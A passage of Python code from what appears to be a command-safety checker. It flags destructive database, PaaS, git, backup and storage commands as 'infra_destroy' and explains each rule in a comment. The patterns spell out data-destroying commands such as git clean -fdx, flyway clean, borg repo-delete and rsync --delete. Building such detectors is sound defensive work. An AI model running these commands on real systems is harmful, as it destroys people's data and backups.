        hits.append("infra_destroy")
    if db_cmd == "drizzle-kit" and db_sub[:1] == ["push"] \
            and any(a == "--force"
                    or a.startswith("--force=")
                    for a in db_sub[1:]):
        hits.append("infra_destroy")
    # Headless CMS whole-store wipes: strapi import deletes
    # all existing data, database and uploads included,
    # before importing the archive (groups left out with
    # --only/--exclude are preserved, the rest still go),
    # and strapi transfer --force replaces the destination
    # data groups with the destructive prompts answered
    # yes; a plain transfer, which stops on those prompts,
    # and strapi export stay allowed. Contentful space
    # delete removes the space and all its content and
    # space environment delete removes the whole
    # environment; space list/export/use stay allowed.
    # Directus schema apply --yes applies the snapshot diff
    # with no prompt, deleting collections and fields the
    # snapshot lacks along with their data; a plain apply,
    # which stops on the prompt, --dry-run, schema
    # snapshot, and database migrate stay allowed.
    if db_cmd == "strapi" and (
            db_sub[:1] == ["import"]
            or (db_sub[:1] == ["transfer"]
                and any(a == "--force"
                        or a.startswith("--force=")
                        for a in db_sub[1:]))):
        hits.append("infra_destroy")
    if db_cmd == "contentful" and db_sub[:2] in (
            ["space", "delete"],
            ["space", "environment"]):
        if db_sub[:2] == ["space", "delete"] \
                or db_sub[2:3] == ["delete"]:
            hits.append("infra_destroy")
    # Contentstack CLI: csdx cm:branches:delete
    # deletes a branch and all content within it;
    # export, import, clone, seed, and audit stay
    # allowed. There is no csdx stack-delete
    # command; the HTTP stack delete gates above.
    if db_cmd == "csdx" \
            and db_sub[:1] == ["cm:branches:delete"]:
        hits.append("infra_destroy")
    if db_cmd == "directus" \
            and db_sub[:2] == ["schema", "apply"] \
            and "--dry-run" not in db_sub \
            and any(a in ("--yes", "-y")
                    or a.startswith("--yes=")
                    for a in db_sub[2:]):
        hits.append("infra_destroy")
    # Drush site install (si/sin/site-install) drops and
    # recreates every table in the target database, and
    # sql:sync copies a source database over the target;
    # sql:dump and status stay allowed. Hasura metadata
    # clear (md/reset aliases) irreversibly clears all
    # engine metadata, and metadata apply completely
    # replaces it with the local files; export, reload,
    # diff, and an apply dry run stay allowed. Craft CMS
    # db/restore restores a backup over the database and
    # db/drop-all-tables drops every table; db/backup and
    # scoped elements/restore stay allowed.
    if cmd == "drush" and sub[:1] in (
            ["site:install"], ["si"], ["sin"],
            ["site-install"], ["sql:sync"], ["sql-sync"]):
        hits.append("infra_destroy")
    if cmd == "hasura" and sub[:1] in (["metadata"], ["md"]) \
            and (sub[1:2] in (["clear"], ["reset"])
                 or (sub[1:2] == ["apply"]
                     and "--dry-run" not in sub)):
        hits.append("infra_destroy")
    if db_cmd == "craft" and db_sub[:1] in (
            ["db/restore"], ["db/drop-all-tables"]):
        hits.append("infra_destroy")
    # Magento setup:uninstall drops the database back to
    # vanilla, removes the deployment config, and clears
    # the var directories; setup:rollback deletes the
    # current code, media, or database before restoring
    # over it, and module:uninstall --remove-data drops
    # the named module's schema and data with it. The
    # php bin/magento wrapper does not hide any of it.
    # setup:upgrade, setup:backup, cache forms, and a
    # module:uninstall without --remove-data, which
    # keeps the module's data, stay allowed.
    if db_cmd == "magento" and (
            db_sub[:1] in (["setup:uninstall"],
                           ["setup:rollback"])
            or (db_sub[:1] == ["module:uninstall"]
                and any(a == "--remove-data"
                        or a.startswith("--remove-data=")
                        for a in db_sub[1:]))):
        hits.append("infra_destroy")
    if db_cmd == "supabase" and db_sub[:2] == ["db", "reset"]:
        hits.append("infra_destroy")
    # The managed-database and WordPress teardowns below
    # also hide behind the package runners and the
    # wp-cli.phar spelling: npx neonctl projects delete
    # removes the whole project, turso db/group destroy
    # the database or every database in the group, and
    # wp db drop/reset/clean plus site empty empty the
    # site database (clean drops every prefixed table).
    # Reads and scoped forms stay allowed: projects and
    # db list, db export/tables, site list, and one named
    # plugin or theme delete.
    if db_cmd == "neonctl" and db_sub[:2] in (
            ["projects", "delete"], ["databases", "delete"]):
        hits.append("infra_destroy")
    if db_cmd == "turso" and db_sub[:2] in (
            ["db", "destroy"], ["group", "destroy"]):
        hits.append("infra_destroy")
    if db_cmd == "wp" and db_sub[:2] in (
            ["db", "drop"], ["db", "reset"], ["db", "clean"],
            ["site", "empty"]):
        hits.append("infra_destroy")
    if db_cmd == "wp" and db_sub[:2] in (
            ["plugin", "delete"], ["plugin", "uninstall"],
            ["theme", "delete"], ["theme", "uninstall"]) \
            and "--all" in db_sub[2:]:
        hits.append("infra_destroy")
    # The PaaS project/site teardowns below are normally run
    # through the same package runners, and the runner
    # spelling hid them: vercel project rm deletes the
    # project with its deployments and env vars, netlify
    # sites:delete the site, supabase projects delete the
    # hosted project and its data, firebase the Firestore
    # database or every collection, wrangler the bucket,
    # database, namespace, or queue itself, surge teardown
    # the published site, heroku apps:destroy the app,
    # hasura metadata clear/reset/apply the engine
    # metadata, and railway delete the project or service.
    # Package names differ from binary names for netlify
    # (netlify-cli), firebase (firebase-tools), and railway
    # (@railway/cli). Reads and scoped forms stay allowed:
    # project and site list, one env var or variable
    # delete, one Firestore path, bucket and database
    # list, and metadata export.
    if db_cmd == "vercel" and db_sub[:2] in (
            ["project", "rm"], ["project", "remove"],
            ["projects", "rm"], ["projects", "remove"]):
        hits.append("infra_destroy")
    if db_cmd in ("netlify", "netlify-cli") and \
            db_sub[:1] == ["sites:delete"]:
        hits.append("infra_destroy")
    if db_cmd == "supabase" and db_sub[:2] == \
            ["projects", "delete"]:
        hits.append("infra_destroy")
    if db_cmd in ("firebase", "firebase-tools") and (
            db_sub[:1] in (["firestore:databases:delete"],
                           ["hosting:sites:delete"],
                           ["projects:delete"])
            or (db_sub[:1] == ["firestore:delete"]
                and "--all-collections" in db_sub)):
        hits.append("infra_destroy")
    # Wrangler through a package runner (npx/yarn/pnpm
    # wrangler ...) carries the same whole-resource deletes
    # as the bare binary: the Worker itself, a Pages
    # project, and the hyperdrive, vectorize, and
    # workflows resources, next to the bucket, database,
    # namespace, and queue forms. One Pages deployment or
    # secret delete and list reads stay allowed.
    if db_cmd == "wrangler" and (
            db_sub[:1] == ["delete"]
            or db_sub[:3] in (
                ["r2", "bucket", "delete"],
                ["kv", "namespace", "delete"],
                ["pages", "project", "delete"])
            or db_sub[:2] in (
                ["d1", "delete"], ["queues", "delete"],
                ["hyperdrive", "delete"],
                ["vectorize", "delete"],
                ["workflows", "delete"])):
        hits.append("infra_destroy")
    if db_cmd == "surge" and db_sub[:1] == ["teardown"]:
        hits.append("infra_destroy")
    if db_cmd == "heroku" and db_sub[:1] in (
            ["apps:destroy"], ["destroy"]):
        hits.append("infra_destroy")
    if db_cmd == "hasura" and db_sub[:1] in (
            ["metadata"], ["md"]) and (
            db_sub[1:2] in (["clear"], ["reset"])
            or (db_sub[1:2] == ["apply"]
                and "--dry-run" not in db_sub)):
        hits.append("infra_destroy")
    if db_cmd in ("railway", "@railway/cli") and (
            db_sub[:1] == ["delete"]
            or db_sub[:2] in (["project", "delete"],
                              ["project", "rm"],
                              ["project", "remove"],
                              ["service", "delete"],
                              ["service", "remove"],
                              ["service", "rm"],
                              ["volume", "delete"],
                              ["bucket", "delete"],
                              ["environment", "delete"])):
        hits.append("infra_destroy")
    # mariadb-admin is the renamed mysqladmin binary and
    # drop deletes the named database with all its tables;
    # both binaries accept the unique-prefix spelling dr.
    # Create, ping, and status stay allowed.
    if cmd in ("mysqladmin", "mariadb-admin") and sub[:1] in (
            ["drop"], ["dr"]):
        hits.append("infra_destroy")
    if db_cmd in ("django-admin", "manage.py") \
            and db_sub[:1] == ["flush"]:
        hits.append("infra_destroy")
    if cmd == "alembic" and sub[:2] == ["downgrade", "base"]:
        hits.append("infra_destroy")
    if cmd == "flask" and sub[:3] == ["db", "downgrade", "base"]:
        hits.append("infra_destroy")
    # The same whole-database wipe through the migration
    # tools the first pass missed: artisan migrate:fresh and
    # db:wipe drop every table (migrate:reset/refresh roll
    # back every migration), mix ecto.drop/reset drop the
    # repo database, sequelize db:drop and
    # db:migrate:undo:all, knex migrate:rollback --all,
    # typeorm schema:drop, flyway clean (drops every object
    # in the configured schemas; cleanDisabled defaults on
    # in current Flyway, so the gated form is the intent and
    # the -cleanDisabled=false follow-up), liquibase
    # drop-all, golang-migrate drop, dbmate drop, and atlas
    # schema clean. One-step rollbacks (artisan
    # migrate:rollback --step=1, ecto.rollback --step 1,
    # sequelize db:migrate:undo, plain knex rollback of the
    # last batch, goose down), migrate/status/info forms,
    # seed undo, and atlas --dry-run stay allowed.
    if db_cmd == "artisan" and db_sub[:1] in (
            ["migrate:fresh"], ["migrate:refresh"],
            ["migrate:reset"], ["db:wipe"],
            ["queue:clear"], ["queue:flush"]):
        hits.append("infra_destroy")
    if cmd == "mix" and (sub[:1] in (["ecto.drop"],
                                     ["ecto.reset"])
                         or (sub[:1] == ["ecto.rollback"]
                             and "--all" in sub)):
        hits.append("infra_destroy")
    if db_cmd in ("sequelize", "sequelize-cli") \
            and db_sub[:1] in (["db:drop"],
                               ["db:migrate:undo:all"]):
        hits.append("infra_destroy")
    if db_cmd == "knex" and db_sub[:1] == ["migrate:rollback"] \
            and "--all" in db_sub:
        hits.append("infra_destroy")
    if db_cmd == "typeorm" and db_sub[:1] == ["schema:drop"]:
        hits.append("infra_destroy")
    if cmd == "flyway" and sub[:1] == ["clean"]:
        hits.append("infra_destroy")
    if cmd == "liquibase" and sub[:1] in (["drop-all"],
                                          ["dropAll"]):
        hits.append("infra_destroy")
    if cmd == "migrate" and sub[:1] == ["drop"]:
        hits.append("infra_destroy")
    if cmd == "dbmate" and sub[:1] == ["drop"]:
        hits.append("infra_destroy")
    if cmd == "atlas" and sub[:2] == ["schema", "clean"] \
            and "--dry-run" not in sub:
        hits.append("infra_destroy")
    # Goose takes driver and connection string positionally
    # before the command (goose -dir x postgres <conn>
    # reset), so the command is the first known goose verb;
    # reset rolls back every migration and down-to 0 is the
    # same endpoint, while down (one) and status stay
    # allowed.
    if cmd == "goose":
        verbs = ("up", "up-by-one", "up-to", "down",
                 "down-to", "redo", "reset", "status",
                 "version", "create", "fix", "validate")
        for i, a in enumerate(args):
            if a in verbs:
                if a == "reset" or (a == "down-to"
                                    and args[i + 1:i + 2]
                                    == ["0"]):
                    hits.append("infra_destroy")
                break
    # Second migration pass, the framework and Rust ORMs the
    # first pass missed: dotnet ef database drop deletes the
    # configured database (--dry-run only names it and stays
    # allowed), Symfony Doctrine database/schema drop execute
    # only with --force (without it they print would-drop and
    # stay allowed), diesel database reset/drop and sqlx
    # database drop/reset (cargo sqlx spelling included) drop
    # the DATABASE_URL database, sea-orm-cli migrate
    # fresh/refresh/reset drop or roll back every table,
    # MikroORM migration:fresh drops the database and
    # schema:drop/schema:fresh execute only with --run
    # (--dump prints SQL and stays allowed; migration:down
    # --to 0 unwinds every migration), Yii migrate/fresh
    # truncates the whole database and migrate/down all
    # reverts every migration, and Adonis migration:fresh
    # drops all tables while migration:reset and
    # migration:rollback --batch=0 roll back everything.
    # One-step rollbacks, migrate/status/info/list forms, and
    # migration generation stay allowed.
    if cmd == "dotnet" and sub[:3] == ["ef", "database",
                                       "drop"] \
            and "--dry-run" not in sub:
        hits.append("infra_destroy")
    if cmd == "dotnet-ef" and sub[:2] == ["database", "drop"] \
            and "--dry-run" not in sub:
        hits.append("infra_destroy")
    if cmd in ("php", "console", "symfony") and any(
            a in ("doctrine:database:drop",
                  "doctrine:schema:drop") for a in args) \
            and ("--force" in args or "-f" in args):
        hits.append("infra_destroy")
    if cmd == "diesel" and sub[:2] in (["database", "reset"],
                                       ["database", "drop"]):
        hits.append("infra_destroy")
    if (cmd == "sqlx" and sub[:2] in (["database", "drop"],
                                      ["database", "reset"])) \
            or (cmd == "cargo" and sub[:3] in (
                ["sqlx", "database", "drop"],
                ["sqlx", "database", "reset"])):
        hits.append("infra_destroy")
    if cmd == "sea-orm-cli" and sub[:1] == ["migrate"]:
        rest = sub[1:]
        while rest and rest[0] in ("-u", "--database-url",
                                   "-d", "--migration-dir",
                                   "-s", "--database-schema"):
            rest = rest[2:]
        if rest[:1] in (["fresh"], ["refresh"], ["reset"]):
            hits.append("infra_destroy")
    if db_cmd == "mikro-orm" and (
            db_sub[:1] == ["migration:fresh"]
            or (db_sub[:1] in (["schema:drop"],
                               ["schema:fresh"])
                and "--run" in db_sub)
            or (db_sub[:1] == ["migration:down"]
                and ("--to=0" in db_sub
                     or db_sub[1:3] == ["--to", "0"]
                     or db_sub[1:3] == ["-t", "0"]))):
        hits.append("infra_destroy")
    yii_args = None
    if cmd == "yii":
        yii_args = args
    elif cmd == "php":
        for i, arg in enumerate(args):
            if arg.rsplit("/", 1)[-1] == "yii":
                yii_args = args[i + 1:]
                break
    if yii_args is not None and (
            yii_args[:1] == ["migrate/fresh"]
            or yii_args[:2] == ["migrate/down", "all"]):
        hits.append("infra_destroy")
    ace_args = None
    if cmd == "ace":
        ace_args = args
    elif cmd == "node" and args[:1] == ["ace"]:
        ace_args = args[1:]
    if ace_args is not None and (
            ace_args[:1] in (["migration:fresh"],
                             ["migration:reset"])
            or (ace_args[:1] == ["migration:rollback"]
                and ("--batch=0" in ace_args
                     or ace_args[1:3] == ["--batch", "0"]))):
        hits.append("infra_destroy")
    # Recovery destruction: deleting the undo path itself. A
    # whole-tree `git clean -fdx` removes every untracked and
    # ignored file (local env files included) with nothing to
    # restore from, `stash clear` drops every stash, expiring
    # reflogs or pruning gc to now removes the objects a bad
    # reset is recovered from, and history rewrites replace
    # every commit. Backup deletion is the same shape one level
    # up. Scoped and read forms stay allowed: clean with a
    # pathspec or -n, stash list/pop/apply, plain gc, a prune
    # horizon that is not now, snapshot listing, dry runs.
    if git_sub[:1] == ["clean"]:
        clean_short, clean_longs = _short_flags(git_sub)
        pathspecs: list[str] = []
        rest = git_sub[1:]
        while rest:
            arg = rest.pop(0)
            if arg in ("-e", "--exclude") and rest:
                rest.pop(0)
            elif not arg.startswith("-"):
                pathspecs.append(arg)
        scoped = any(p not in (".", "./") for p in pathspecs)
        if ("f" in clean_short or "force" in clean_longs) \
                and "n" not in clean_short \
                and "dry-run" not in clean_longs and not scoped:
            hits.append("infra_destroy")
    if git_sub[:2] == ["stash", "clear"]:
        hits.append("infra_destroy")
    if git_sub[:2] == ["reflog", "expire"] and any(
            a in ("--expire=now", "--expire-unreachable=now")
            or (a in ("--expire", "--expire-unreachable")
                and i + 1 < len(git_sub)
                and git_sub[i + 1] == "now")
            for i, a in enumerate(git_sub)):
        hits.append("infra_destroy")
    if git_sub[:1] == ["gc"] and any(
            a == "--prune=now"
            or (a == "--prune" and i + 1 < len(git_sub)
                and git_sub[i + 1] == "now")
            for i, a in enumerate(git_sub)):
        hits.append("infra_destroy")
    if git_sub[:1] == ["filter-branch"] or (
            git_sub[:1] == ["filter-repo"]
            and "--analyze" not in git_sub):
        hits.append("infra_destroy")
    if cmd == "git-filter-repo" and "--analyze" not in args:
        hits.append("infra_destroy")
    if cmd == "restic" and not dry_run and (
            sub[:1] == ["prune"]
            or (sub[:1] == ["forget"] and (
                "--prune" in sub
                or any(a.startswith("--keep-") for a in sub)))):
        hits.append("infra_destroy")
    # Borg 2 ships as borg2 (Debian borgbackup2) and as a
    # borg binary speaking the 2.x syntax: prune, delete,
    # recreate, and check keep their names, and the whole
    # repository delete split out as repo-delete (rdelete
    # in early 2.0 betas). Judging only the borg 1 head
    # let every borg2 form through.
    if cmd in ("borg", "borg2") and not dry_run \
            and sub[:1] in (["prune"], ["delete"],
                            ["repo-delete"], ["rdelete"]):
        hits.append("infra_destroy")
    # Restic repair snapshots and rewrite only add modified
    # snapshots by default; --forget removes the originals
    # after creating the replacements, and upstream warns
    # repairing and deleting broken snapshots causes data
    # loss. Without --forget (or --forget=false), and the
    # dry-run forms, stay allowed. Key remove cannot remove
    # the key in use, so it is scoped rotation and stays
    # allowed, like repair index.
    if cmd == "restic" and not dry_run and "-n" not in sub \
            and (sub[:2] == ["repair", "snapshots"]
                 or sub[:1] == ["rewrite"]) \
            and any(a == "--forget"
                    or a.startswith("--forget=true")
                    for a in sub):
        hits.append("infra_destroy")
    # Borg recreate replaces archives in place; with an
    # exclude/pattern filter it permanently deletes the
    # filtered files from every recreated archive, which
    # upstream calls potentially dangerous. Plain recreate
    # (recompress, re-chunk), --target (original kept), and
    # dry runs stay allowed, as does compact, which only
    # frees space from already-deleted data.
    if cmd in ("borg", "borg2") and not dry_run \
            and "-n" not in sub and sub[:1] == ["recreate"] \
            and not any(a == "--target"
                        or a.startswith("--target=")
                        for a in sub) \
            and any(a in ("-e", "--exclude", "--exclude-from",
                          "--exclude-if-present",
                          "--exclude-caches", "--pattern",
                          "--patterns-from")
                    or a.startswith(("--exclude=", "--pattern="))
                    for a in sub):
        hits.append("infra_destroy")
    # Borg check is read-only by default, but --repair is
    # lossy by design: upstream warns it might remove whole
    # archives from the manifest, replace corrupt or lost
    # chunks with zeroes, and delete orphaned chunks, and
    # recommends backing up the repository first. Borgmatic
    # check --repair drives the same mode from a config.
    # Plain check, --verify-data, duplicacy check -fossils
    # (read-only, includes fossil chunks), restic check
    # --read-data, and restic migrate upgrade_repo_v2
    # (one-way format bump, data preserved) stay allowed.
    if cmd in ("borg", "borg2", "borgmatic", "attic") \
            and not dry_run \
            and sub[:1] == ["check"] and "--repair" in sub:
        hits.append("infra_destroy")
    # Borg debug put-obj/delete-obj write raw repository
    # storage: upstream calls them potentially very
    # dangerous, they do not check whether the object is
    # in use and update neither the chunk index nor any
    # metadata pointing at it, like kopia blob delete.
    # Read-only debug forms (get-obj, convert-profile)
    # stay allowed, as do borg2 key remove (the admin key
    # and the last remaining key cannot be removed, so it
    # is scoped rotation like restic key remove), transfer
    # (only adds archives, never deletes), repo-compress
    # (rewrites packs preserving objects), and compact
    # --threshold 0 (only disables the space gate on the
    # routine unused-chunk reclaim plain compact does).
    if cmd in ("borg", "borg2") and sub[:2] in (
            ["debug", "delete-obj"], ["debug", "put-obj"]):
        hits.append("infra_destroy")
    # Borg append-only mode is the repository's immutability
    # guard: borg will never overwrite or delete committed
    # data while it is on. `borg config REPO append_only 0`
    # is the documented off switch, and --delete removes the
    # key entirely, so the next prune/delete permanently
    # removes data the guard was holding. Turning it on,
    # reading it, listing config, other keys (storage_quota,
    # additional_free_space), and --cache edits (the cache
    # config, not the repository's) stay allowed.
    if cmd in ("borg", "borg2") and sub[:1] == ["config"]:
        rest = sub[1:]
        cache = any(a in ("-c", "--cache")
                    or (a.startswith("-")
                        and not a.startswith("--")
                        and "c" in a[1:])
                    for a in rest)
        delete = any(a == "--delete"
                     or (a.startswith("--del")
                         and len(a) >= 5)
                     or (a.startswith("-")
                         and not a.startswith("--")
                         and "d" in a[1:])
                     for a in rest)
        positional = [a for a in rest
                      if not a.startswith("-")]
        for i, a in enumerate(positional):
            if a != "append_only" or cache:
                continue
            value = (positional[i + 1].lower()
                     if i + 1 < len(positional) else None)
            if delete and value is None:
                hits.append("infra_destroy")
            elif value is not None and (
                    value in ("false", "no", "off")
                    or set(value) == {"0"}):
                hits.append("infra_destroy")
    # Borg upgrade without --inplace first makes a hardlink
    # backup copy of the repository; --inplace (older -i)
    # rewrites it with no way back, and upstream warns it
    # can permanently damage the repository. Plain upgrade
    # and dry runs stay allowed, as do key import (scoped
    # credential restore), duplicity cleanup --force (only
    # extraneous files, complete sets preserved), duplicati
    # compact/vacuum (routine repack and database vacuum),
    # and restic rebuild-index (index is rebuilt, data kept).
    if cmd == "borg" and not dry_run and "-n" not in sub \
            and sub[:1] == ["upgrade"] \
            and any(a == "--inplace" or a == "-i" for a in sub):
        hits.append("infra_destroy")
    # Kopia snapshot fix only previews by default; --commit
    # rewrites the snapshot manifests, removing references
    # to invalid files or to the named files from every
    # matching snapshot. Without --commit (or
    # --commit=false) the manifests are untouched and it
    # stays allowed, like kopia maintenance set --owner,
    # which only moves maintenance ownership.
    if cmd == "kopia" and sub[:2] == ["snapshot", "fix"] \
            and sub[2:3] in (["invalid-files"], ["remove-files"]) \
            and any(a == "--commit"
                    or a.startswith("--commit=true")
                    for a in sub):
        hits.append("infra_destroy")
    # Velero schedule delete stops every future backup the
    # schedule would have made, like aws backup
    # delete-backup-plan; the backups it already made
    # survive, and pause/unpause/get/describe stay allowed.
    # Velero uninstall removes the namespace, CRDs, and RBAC
    # (every Backup/Schedule record with them), like
    # istioctl uninstall; the objects in the bucket survive
    # but nothing is left that can restore them.
    # Deleting a backup/snapshot location removes the only
    # pointer Velero has to the bucket or snapshot provider,
    # like schedule delete: stored backups survive but no
    # future backup lands there and nothing can restore from
    # it until the location is recreated. Restore delete only
    # removes the Restore record and its log/results files,
    # never restored objects, so it stays allowed.
    if cmd == "velero" and not dry_run and (
            sub[:2] == ["backup", "delete"]
            or sub[:2] == ["delete", "backup"]
            or sub[:2] == ["schedule", "delete"]
            or sub[:2] in (["backup-location", "delete"],
                           ["snapshot-location", "delete"],
                           ["delete", "backup-location"],
                           ["delete", "snapshot-location"])
            or sub[:1] == ["uninstall"]):
        hits.append("infra_destroy")
    if cmd == "heroku" and sub[:1] == ["pg:backups:destroy"]:
        hits.append("infra_destroy")
    # Kopia snapshot delete and expire only preview without
    # --delete (the hidden --unsafe-ignore-source is its
    # alias on delete); with it they remove the snapshot
    # manifests, like borg delete. The preview forms and
    # --delete=false stay allowed.
    if cmd == "kopia" and sub[:2] in (
            ["snapshot", "delete"], ["snapshot", "expire"]) \
            and any(a in ("--delete", "--unsafe-ignore-source")
                    or a.startswith("--delete=true")
                    for a in sub):
        hits.append("infra_destroy")
    # Kopia blob delete, blob gc, and content delete are
    # hidden commands upstream gates behind dangerous-commands
    # because they destroy repository storage directly, below
    # the snapshot layer. Maintenance with --safety=none
    # disables every GC safety margin; upstream warns it can
    # delete live blobs and corrupt the repository. Plain and
    # --full maintenance, blob/content reads, and repository
    # disconnect (local config only) stay allowed.
    if cmd == "kopia" and (
            sub[:2] in (["blob", "delete"], ["blob", "gc"],
                        ["content", "delete"])
            or (sub[:2] == ["maintenance", "run"] and any(
                a == "--safety=none"
                or (a == "--safety" and i + 1 < len(sub)
                    and sub[i + 1] == "none")
                for i, a in enumerate(sub)))):
        hits.append("infra_destroy")
    # Kopia retention is the union of the six keep-* counts,
    # so zeroing one (the common --keep-hourly 0 tuning)
    # keeps the rest and stays allowed; zeroing all six in
    # one policy set leaves no rule that claims any snapshot,
    # so the next snapshot run expires the whole history,
    # like borg prune --keep-daily 0.
    if cmd == "kopia" and sub[:2] == ["policy", "set"]:
        keep = {}
        for i, a in enumerate(sub):
            flag, eq, val = a.partition("=")
            if flag.startswith("--keep-"):
                if eq:
                    keep[flag] = val
                elif i + 1 < len(sub):
                    keep[flag] = sub[i + 1]
        if all(keep.get(flag) == "0"
               for flag in ("--keep-latest", "--keep-hourly",
                            "--keep-daily", "--keep-weekly",
                            "--keep-monthly", "--keep-annual")):
            hits.append("infra_destroy")
    # Postgres backup managers, same shape as borg delete
    # above: pgbackrest stanza-delete permanently removes
    # every backup and WAL archive for the stanza, and
    # barman delete removes the named backup. The cloud
    # variant deletes by backup id, or by a retention policy
    # zeroed to REDUNDANCY 0 / a zero recovery window, which
    # claims every backup; a real redundancy count and
    # --dry-run stay allowed, as do info/backup/list reads.
    if cmd == "pgbackrest" and sub[:1] == ["stanza-delete"]:
        hits.append("infra_destroy")
    if cmd == "barman" and sub[:1] == ["delete"] \
            and len(sub) > 2:
        hits.append("infra_destroy")
    if cmd == "barman-cloud-backup-delete" \
            and "--dry-run" not in args:
        policy = ""
        for i, a in enumerate(args):
            if a in ("-r", "--retention-policy") \
                    and i + 1 < len(args):
                policy = args[i + 1]
            elif a.startswith("--retention-policy="):
                policy = a.split("=", 1)[1]
        zero_policy = bool(re.fullmatch(
            r"(?i)\s*(redundancy\s+0|recovery\s+window\s+of\s+0"
            r"\s+(days|weeks|months))\s*", policy))
        if zero_policy or any(
                a in ("-b", "--backup-id")
                or a.startswith("--backup-id=")
                or (a.startswith("-b") and len(a) > 2)
                for a in args):
            hits.append("infra_destroy")
    # wal-g delete only previews until --confirm. With it,
    # everything (FORCE also takes permanent backups), a
    # retain count of zero, and target (one named backup,
    # like barman delete) remove backup history; retain with
    # a real count and before <name> are the routine
    # retention shapes, like borg prune --keep-daily 7.
    if cmd == "wal-g" and sub[:1] == ["delete"] \
            and "--confirm" in sub:
        mode = sub[1:2]
        retain_zero = False
        if mode == ["retain"]:
            nums = [a for a in sub[2:]
                    if a not in ("FULL", "FIND_FULL")
                    and not a.startswith("-")]
            retain_zero = bool(nums) and nums[0] == "0"
        if mode in (["everything"], ["target"]) or retain_zero:
            hits.append("infra_destroy")
    # Backup-history deletion through the older tools, same
    # shape as restic forget --prune and borg prune above.
    # Duplicity only lists without --force, so the listing
    # form stays allowed; rdiff-backup remove increments
    # deletes even without --force (one session at a time).
    # Collection-status/verify/list reads stay allowed.
    if cmd == "duplicity" and sub[:1] in (
            ["remove-older-than"], ["remove-all-but-n-full"],
            ["remove-all-inc-of-but-n-full"], ["ro"], ["ra"],
            ["ri"]) and "--force" in args:
        hits.append("infra_destroy")
    if cmd == "rdiff-backup" and (
            sub[:2] == ["remove", "increments"]
            or "--remove-older-than" in args):
        hits.append("infra_destroy")
    # System-snapshot and archive deletion, same shape as
    # borg delete above: timeshift --delete/--delete-all and
    # snapper delete (one snapshot or a range) remove the
    # rollback points themselves; tarsnap --delete/-d removes
    # a stored archive. Listing and creating snapshots or
    # archives stays allowed.
    if cmd == "timeshift" and (
            "--delete" in args or "--delete-all" in args):
        hits.append("infra_destroy")
    if cmd == "snapper" and sub[:1] == ["delete"]:
        hits.append("infra_destroy")
    if cmd == "tarsnap" and any(
            a == "--delete" or (a.startswith("-")
                                and not a.startswith("--")
                                and "d" in a[1:])
            for a in args):
        hits.append("infra_destroy")
    # Retention pruning through the remaining backup tools,
    # same shape as borg prune above: btrbk prune deletes
    # snapshots and backups to the configured retention and
    # --wipe deletes all but the latest; backintime
    # remove/smart-remove deletes its snapshots; duplicacy
    # prune deletes revisions and chunks. Dry runs, btrbk
    # clean (incomplete backups only), routine runs that
    # preserve, and listing stay allowed.
    if cmd == "btrbk" and not dry_run and "-n" not in args \
            and "--preserve" not in args and "-p" not in args \
            and (sub[:1] == ["prune"] or "--wipe" in args):
        hits.append("infra_destroy")
    if cmd == "backintime" and (
            sub[:1] in (["remove"],
                        ["remove-and-do-not-ask-again"],
                        ["smart-remove"])
            or any(a in ("--remove",
                         "--remove-and-do-not-ask-again",
                         "--smart-remove") for a in args)):
        hits.append("infra_destroy")
    if cmd == "duplicacy" and sub[:1] == ["prune"] \
            and not dry_run and "-dry-run" not in args \
            and "-d" not in args:
        hits.append("infra_destroy")
    # The wrappers and older tools around the same history:
    # borgmatic prune/delete drive borg prune/delete from a
    # config file, sanoid --prune-snapshots/--force-prune and
    # --cron purge expired ZFS snapshots (--readonly only
    # simulates), syncoid --delete-target-snapshots destroys
    # target snapshots the source no longer has and
    # --force-delete destroys the target dataset itself,
    # attic delete removes an archive or the repository,
    # duplicati delete/purge drop backup versions or purge
    # files from every version. Creating, listing, checking,
    # and dry runs stay allowed.
    if cmd == "borgmatic" and not dry_run and sub[:1] in (
            ["prune"], ["delete"]):
        hits.append("infra_destroy")
    if cmd == "sanoid" and "--readonly" not in args and any(
            a in ("--prune-snapshots", "--force-prune", "--cron")
            for a in args):
        hits.append("infra_destroy")
    if cmd == "syncoid" and any(
            a in ("--delete-target-snapshots", "--force-delete")
            for a in args):
        hits.append("infra_destroy")
    # Attic prune is borg prune under its older name and
    # deletes every archive the retention rules do not
    # keep; it was missed when attic delete was added.
    # Duplicati repair aligns the local database and the
    # remote storage, deleting remote files the database
    # does not know, and purge-broken-files removes every
    # unrestorable file from the database and remote
    # storage, including parts that could still restore.
    # list-broken-files only reports, and dry runs of
    # either stay allowed. Passphrase changes (borg key
    # change-passphrase, restic key passwd, kopia
    # repository change-password, attic change-passphrase)
    # are credential rotation and stay allowed.
    if cmd == "attic" and (sub[:1] == ["delete"]
                           or (sub[:1] == ["prune"]
                               and not dry_run)):
        hits.append("infra_destroy")
    if cmd in ("duplicati", "duplicati-cli") and not dry_run \
            and sub[:1] in (["delete"], ["purge"], ["repair"],
                            ["purge-broken-files"]):
        hits.append("infra_destroy")
    # Whole-container recursive delete through the Azure
    # transfer client, and bucket deletion in the Garage
    # object store: one named object and listing stay
    # allowed, as does azcopy --dry-run.
    if cmd == "azcopy" and sub[:1] == ["remove"] \
            and not dry_run and any(
                a == "--recursive"
                or a.startswith("--recursive=true")
                for a in sub):
        hits.append("infra_destroy")
    if cmd == "garage" and sub[:2] == ["bucket", "delete"]:
        hits.append("infra_destroy")
    if cmd == "rclone" and sub[:1] == ["purge"] and not dry_run:
        hits.append("infra_destroy")
    # Mirror sync with delete semantics: the destination is
    # made to match the source by deleting everything the
    # source does not have, so an empty or wrong source
    # empties the destination bucket or directory. The same
    # unbounded shape as rclone delete above, spelled as a
    # sync. Plain copy/sync without the delete option, and
    # dry runs, stay allowed. rclone move and rsync
    # --remove-source-files are the source-side mirror:
    # every transferred file is deleted at the source.
    if cmd == "rsync" and not dry_run and "n" not in short \
            and not any(a in ("--max-delete=0",)
                        or (a == "--max-delete"
                            and args[args.index(a) + 1:
                                     args.index(a) + 2] == ["0"])
                        for a in args) and any(
                a == "--del" or a == "--remove-source-files"
                or a.startswith("--delete")
                for a in args):
        hits.append("infra_destroy")
    if cmd == "rclone" and sub[:1] in (["sync"], ["move"]) \
            and not dry_run and "-n" not in args:
        hits.append("infra_destroy")
    if cmd == "aws" and not dry_run and (
            (sub[:2] == ["s3", "sync"] and "--delete" in sub)
            or (sub[:2] == ["s3", "mv"]
                and "--recursive" in sub)):
        hits.append("infra_destroy")
    if cmd == "gsutil" and not dry_run \
            and sub[:1] == ["rsync"] and any(
                a.startswith("-") and not a.startswith("--")
                and "d" in a[1:] for a in sub[1:]):
